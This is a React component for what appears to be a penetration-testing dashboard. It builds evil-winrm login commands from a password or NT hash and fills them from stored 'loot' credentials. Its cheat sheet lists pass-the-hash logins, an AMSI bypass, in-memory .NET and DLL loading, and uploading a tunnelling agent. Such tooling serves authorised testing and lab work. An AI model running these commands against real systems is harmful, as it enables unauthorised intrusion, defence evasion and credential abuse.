import { useMemo, useState, useSyncExternalStore } from "react";
import { ChevronDown, Copy } from "lucide-react";
import { winrmPlan } from "@/lib/winrm-plan";
import { LootPick } from "@/components/loot-card";
import { lootPull } from "@/lib/loot";
import { getGlobals, getGlobalsServer, subscribeGlobals } from "@/lib/desk-globals";
import { useGlobalField } from "@/lib/use-global-field";

const control = "min-h-11 w-full rounded-lg border border-border bg-bg px-3 text-sm text-fg outline-none";

type SheetRow = {
  id: string;
  command: string;
  note: string;
};

const HELP_GROUPS: { heading: string; rows: SheetRow[] }[] = [
  {
    heading: "INSIDE THE PROMPT",
    rows: [
      {
        id: "menu",
        command: "menu",
        note: "Lists Evil-WinRM's built-in commands. -h and --help are launch flags. They do nothing at this prompt.",
      },
      {
        id: "upload",
        command: "upload /tmp/ligolo_agent.exe C:\\Users\\Public\\ligolo_agent.exe",
        note: "File from Kali onto the host. Typed here, not in cmd. Use absolute paths.",
      },
      {
        id: "download",
        command: "download C:\\Users\\<user>\\Desktop\\proof.txt /tmp/proof.txt",
        note: "File from the host back to Kali. Use absolute paths.",
      },
      {
        id: "services",
        command: "services",
        note: "Each service, its binary path, and whether this account can start it. Admin is not required.",
      },
      {
        id: "bypass",
        command: "Bypass-4MSI",
        note: "Built-in AMSI bypass for this session. Run it before a script that AMSI blocks.",
      },
      {
        id: "invoke-binary",
        command: "Invoke-Binary /path/to/Local.exe",
        note: "Runs a .NET assembly from Kali in memory. Launch with -e /path/to/exes. Run Bypass-4MSI, then menu, so the function is loaded. -s is the scripts folder, not this.",
      },
      {
        id: "script",
        command: "Script.ps1",
        note: "Launch with -s /path/to/scripts, then type the filename. menu lists the functions it added.",
      },
      {
        id: "dll",
        command: "Dll-Loader -local -path C:\\Users\\Public\\Local.dll",
        note: "Loads a DLL in memory. A .ps1 uses -s and the filename, not Dll-Loader. Run Bypass-4MSI, then menu, first.",
      },
    ],
  },
  {
    heading: "LAUNCH ON KALI",
    rows: [
      {
        id: "connect-pass",
        command: "evil-winrm -i <ip> -u <user> -p '<pass>'",
        note: "Plain WinRM, port 5985. The command box above builds this line.",
      },
      {
        id: "connect-hash",
        command: "evil-winrm -i <ip> -u <user> -H <nt_hash>",
        note: "Pass-the-Hash. -H is the NT hash, 32 hex characters. Do not pass -p and -H together.",
      },
      {
        id: "connect-ssl",
        command: "evil-winrm -i <ip> -u <user> -p '<pass>' -S",
        note: "-S is HTTPS, port 5986.",
      },
      {
        id: "connect-dirs",
        command: "evil-winrm -i <ip> -u <user> -p '<pass>' -s /path/to/scripts -e /path/to/exes",
        note: "-s is the Kali folder of .ps1 files. -e is the Kali folder of .NET executables.",
      },
    ],
  },
  {
    heading: "POWERSHELL IN THE SESSION",
    rows: [
      {
        id: "whoami",
        command: "whoami /all",
        note: "First command. User, groups, and privileges.",
      },
      {
        id: "ipconfig",
        command: "ipconfig /all",
        note: "Adapters and addresses on this host.",
      },
      {
        id: "net-user",
        command: "net user",
        note: "Local accounts. net user <user> is one account.",
      },
      {
        id: "dir",
        command: "Get-ChildItem -Force",
        note: "This directory, including hidden files.",
      },
    ],
  },
];

function CopyButton({ text, label }: { text: string; label: string }) {
  const [copied, setCopied] = useState(false);
  return (
    <button
      type="button"
      aria-label={copied ? `Copied ${label}` : `Copy ${label}`}
      onClick={() => {
        void navigator.clipboard.writeText(text).then(
          () => {
            setCopied(true);
            window.setTimeout(() => setCopied(false), 1200);
          },
          () => setCopied(false),
        );
      }}
      className="inline-flex min-h-11 shrink-0 items-center gap-1 rounded-lg px-2 text-xs text-muted hover:text-fg"
    >
      <Copy className="size-3.5" aria-hidden="true" />
      {copied ? "Copied" : "Copy"}
    </button>
  );
}

function WinrmHelp() {
  const [open, setOpen] = useState(false);
  return (
    <div className="border-t border-border">
      <button
        type="button"
        onClick={() => setOpen((value) => !value)}
        aria-expanded={open}
        aria-controls="winrm-help"
        className="flex w-full items-start gap-3 px-4 py-3 text-left"
      >
        <ChevronDown className={"mt-0.5 size-4 shrink-0 text-muted " + (open ? "rotate-180" : "")} aria-hidden="true" />
        <span className="min-w-0">
          <span className="block font-mono text-xs text-primary">Help me — Evil-WinRM cheat sheet</span>
          <span className="mt-1 block text-sm text-muted">
            Typed at the *Evil-WinRM* PS&gt; prompt. -h and --help do not work there. Type menu.
          </span>
        </span>
      </button>
      {open ? (
        <div id="winrm-help" className="flex flex-col gap-4 px-4 pb-4">
          <p className="rounded-lg border border-border bg-bg px-3 py-2 font-mono text-xs leading-relaxed text-fg">
            Inside lines are typed at *Evil-WinRM* PS C:\Users\&lt;user&gt;&gt;. Launch lines are typed on Kali, before that prompt.
          </p>
          {HELP_GROUPS.map((group) => (
            <div key={group.heading} className="flex flex-col gap-2">
              <p className="font-mono text-xs tracking-wide text-muted">{group.heading}</p>
              {group.rows.map((row) => (
                <div key={row.id} className="rounded-lg border border-border bg-bg px-3 py-2">
                  <div className="flex items-start justify-between gap-2">
                    <pre className="min-w-0 whitespace-pre-wrap break-all font-mono text-xs leading-relaxed text-primary">{row.command}</pre>
                    <CopyButton text={row.command} label={row.command} />
                  </div>
                  <p className="mt-1 text-sm text-muted">{row.note}</p>
                </div>
              ))}
            </div>
          ))}
        </div>
      ) : null}
    </div>
  );
}

export function WinrmCard() {
  const globals = useSyncExternalStore(subscribeGlobals, getGlobals, getGlobalsServer);
  const [host, setHost] = useGlobalField(globals.target);
  const [user, setUser] = useState("");
  const [secret, setSecret] = useState("");
  const [mode, setMode] = useState<"pass" | "hash">("pass");
  const [ssl, setSsl] = useState(false);
  const [copied, setCopied] = useState(false);
  const plan = useMemo(() => winrmPlan({ host, user, secret, mode, ssl }), [host, user, secret, mode, ssl]);
  const ready = !("error" in plan);

  async function copy() {
    if (!ready) return;
    try {
      await navigator.clipboard.writeText(plan.command);
      setCopied(true);
      window.setTimeout(() => setCopied(false), 1200);
    } catch {
      setCopied(false);
    }
  }

  return (
    <article id="panel-winrm" className="min-w-0 scroll-mt-4 overflow-hidden rounded-lg border border-primary bg-surface">
      <div className="border-b border-border px-4 py-3">
        <p className="font-mono text-xs text-primary">Shell</p>
        <h2 className="text-lg font-semibold">evil-winrm</h2>
        <p className="mt-1 text-sm text-muted">
          The Windows shell after the login already worked. This card only builds the command. Paste it into your own terminal.
        </p>
      </div>
      <div className="grid gap-3 px-4 py-4 sm:grid-cols-2">
        <label className="flex flex-col gap-1 text-sm">
          <span className="font-mono text-xs tracking-wide text-muted">TARGET</span>
          <input className={control} value={host} onChange={(event) => setHost(event.target.value)} placeholder="10.10.10.10" spellCheck={false} />
        </label>
        <label className="flex flex-col gap-1 text-sm">
          <span className="font-mono text-xs tracking-wide text-muted">USER</span>
          <input className={control} value={user} onChange={(event) => setUser(event.target.value)} placeholder="administrator" spellCheck={false} />
        </label>
        <label className="flex flex-col gap-1 text-sm">
          <span className="font-mono text-xs tracking-wide text-muted">SECRET</span>
          <select className={control} value={mode} onChange={(event) => setMode(event.target.value === "hash" ? "hash" : "pass")}>
            <option value="pass">Password, -p</option>
            <option value="hash">NT hash, -H</option>
          </select>
        </label>
        <label className="flex flex-col gap-1 text-sm">
          <span className="font-mono text-xs tracking-wide text-muted">{mode === "hash" ? "NT HASH" : "PASSWORD"}</span>
          <input className={control} value={secret} onChange={(event) => setSecret(event.target.value)} placeholder={mode === "hash" ? "32 hex characters" : ""} spellCheck={false} />
        </label>
        <LootPick
          kinds={["user", "pass", "nt"]}
          onPick={(item) => {
            const pull = lootPull(item, "winrm");
            if (pull.user) setUser(pull.user);
            if (pull.auth === "hash") {
              setSecret(pull.hash);
              setMode("hash");
            } else if (pull.auth === "pass") {
              setSecret(pull.password);
              setMode("pass");
            }
          }}
        />
        <label className="flex flex-col gap-1 text-sm sm:col-span-2">
          <span className="font-mono text-xs tracking-wide text-muted">PORT</span>
          <select className={control} value={ssl ? "https" : "http"} onChange={(event) => setSsl(event.target.value === "https")}>
            <option value="http">5985, plain</option>
            <option value="https">5986, HTTPS (-S)</option>
          </select>
        </label>
      </div>
      <div className="flex flex-col gap-3 px-4 pb-4">
        <div className="flex items-center justify-between gap-2">
          <p className="font-mono text-xs tracking-wide text-muted">COMMAND</p>
          <button type="button" onClick={() => void copy()} disabled={!ready} className="inline-flex min-h-11 items-center gap-1 rounded-lg px-2 text-xs text-muted disabled:opacity-40">
            <Copy className="size-3.5" aria-hidden="true" />
            {copied ? "Copied" : "Copy"}
          </button>
        </div>
        <pre className="whitespace-pre-wrap break-all rounded-lg bg-bg p-3 font-mono text-xs leading-relaxed text-fg">
          {ready ? plan.command : plan.error}
        </pre>
        {ready ? <p className="text-sm text-fg">{plan.why}</p> : null}
      </div>
      <WinrmHelp />
    </article>
  );
}
